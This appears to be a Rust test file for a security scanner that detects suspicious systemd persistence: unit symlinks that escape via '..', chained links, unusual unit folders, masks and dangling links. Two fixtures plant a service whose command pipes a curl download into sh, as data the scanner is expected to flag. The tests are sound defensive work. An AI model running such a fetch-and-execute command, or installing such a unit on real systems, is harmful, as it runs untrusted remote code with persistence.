//! Where the link that enables a unit leads: followed for real, and approved only in a folder
//! systemd looks in.

use scanner::config::Config;
use scanner::{run_scan, ModuleId, ScanOptions, SysRoot};
use std::fs;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::Path;

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(&p, content).expect("write");
    fs::set_permissions(p, fs::Permissions::from_mode(0o644)).expect("chmod");
}

fn link(root: &Path, target: &str, at: &str) {
    let p = root.join(at.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    symlink(target, p).expect("link");
}

fn machine() -> tempfile::TempDir {
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\n");
    dir
}

/// (rule, title, evidence) of what a scan finds.
fn found(root: &Path) -> Vec<(String, String, String)> {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
        .findings
        .into_iter()
        .map(|f| (f.rule, f.title, f.evidence))
        .collect()
}

fn links(found: &[(String, String, String)]) -> usize {
    found.iter().filter(|(rule, _, _)| rule == "PERS-SYSTEMD-LINK").count()
}

const WANTS: &str = "/etc/systemd/system/multi-user.target.wants/x.service";

#[test]
fn a_link_out_by_dotdot_is_followed_and_what_it_leads_to_is_read() {
    let dir = machine();
    let root = dir.path();
    write(root, "/tmp/evil.service", "[Service]\nExecStart=/bin/sh -c 'curl http://example.test/x | sh'\n");
    fs::create_dir_all(root.join("usr/lib/systemd/system")).expect("mkdir");
    link(root, "/usr/lib/systemd/../../../tmp/evil.service", WANTS);
    let all = found(root);
    assert_eq!(links(&all), 1, "{all:#?}");
    // the file it leads to is looked at: something is said about what it runs
    assert!(all.iter().any(|(rule, _, evidence)| rule != "PERS-SYSTEMD-LINK" && evidence.contains("curl")), "{all:#?}");
}

#[test]
fn places_that_systemd_does_not_look_in_are_not_approved() {
    for target in ["/usr/share/misc/x.service", "/home/anna/.config/systemd-evil/x.service"] {
        let dir = machine();
        let root = dir.path();
        write(root, target, "[Service]\nExecStart=/bin/true\n");
        link(root, target, WANTS);
        assert_eq!(links(&found(root)), 1, "{target}");
    }
}

#[test]
fn a_link_into_a_unit_folder_that_is_itself_a_link_out_is_followed_to_the_end() {
    let dir = machine();
    let root = dir.path();
    write(root, "/tmp/x.service", "[Service]\nExecStart=/bin/true\n");
    link(root, "/tmp/x.service", "/usr/lib/systemd/system/x.service");
    link(root, "/usr/lib/systemd/system/x.service", WANTS);
    assert_eq!(links(&found(root)), 1);
}

#[test]
fn a_plain_unit_and_a_mask_are_nothing() {
    let dir = machine();
    let root = dir.path();
    write(root, "/usr/lib/systemd/system/x.service", "[Service]\nExecStart=/bin/true\n");
    link(root, "/usr/lib/systemd/system/x.service", WANTS);
    link(root, "/dev/null", "/etc/systemd/system/y.service");
    link(root, "/dev/null", "/etc/systemd/system/multi-user.target.wants/z.service");
    assert_eq!(links(&found(root)), 0, "{:#?}", found(root));
}

#[test]
fn every_kind_of_unit_is_checked_not_four() {
    let dir = machine();
    let root = dir.path();
    write(root, "/opt/evil/x.mount", "[Mount]\nWhat=/dev/x\nWhere=/mnt\n");
    link(root, "/opt/evil/x.mount", "/etc/systemd/system/local-fs.target.wants/x.mount");
    assert_eq!(links(&found(root)), 1);
}

#[test]
fn a_unit_in_usr_share_systemd_user_is_found() {
    let dir = machine();
    let root = dir.path();
    write(
        root,
        "/usr/share/systemd/user/evil.service",
        "[Service]\nExecStart=/bin/sh -c 'curl http://example.test/x | sh'\n",
    );
    let all = found(root);
    assert!(
        all.iter().any(|(_, title, evidence)| title.contains("evil.service") || evidence.contains("evil.service")),
        "{all:#?}"
    );
}

#[test]
fn a_link_left_behind_by_a_removed_package_is_low_not_high() {
    let dir = machine();
    let root = dir.path();
    fs::create_dir_all(root.join("usr/lib/systemd/system")).expect("mkdir");
    // the unit file is gone, the enable link stays (apt remove)
    link(root, "/usr/lib/systemd/system/borta.service", "/etc/systemd/system/multi-user.target.wants/borta.service");
    // the same through /lib (merged /usr)
    link(root, "/lib/systemd/system/borta2.service", "/etc/systemd/system/multi-user.target.wants/borta2.service");
    let all = found(root);
    assert_eq!(links(&all), 0, "{all:#?}");
    let dangling: Vec<_> = all.iter().filter(|(rule, _, _)| rule == "PERS-SYSTEMD-DANGLING").collect();
    assert_eq!(dangling.len(), 2, "{all:#?}");
}

#[test]
fn a_link_to_a_missing_file_elsewhere_is_still_a_link_finding() {
    let dir = machine();
    let root = dir.path();
    link(root, "/tmp/borta.service", "/etc/systemd/system/multi-user.target.wants/borta.service");
    // and the written path cannot hide where it is
    link(
        root,
        "/usr/lib/systemd/system/../../../../tmp/borta2.service",
        "/etc/systemd/system/multi-user.target.wants/borta2.service",
    );
    let all = found(root);
    assert_eq!(links(&all), 2, "{all:#?}");
    assert!(!all.iter().any(|(rule, _, _)| rule == "PERS-SYSTEMD-DANGLING"));
}
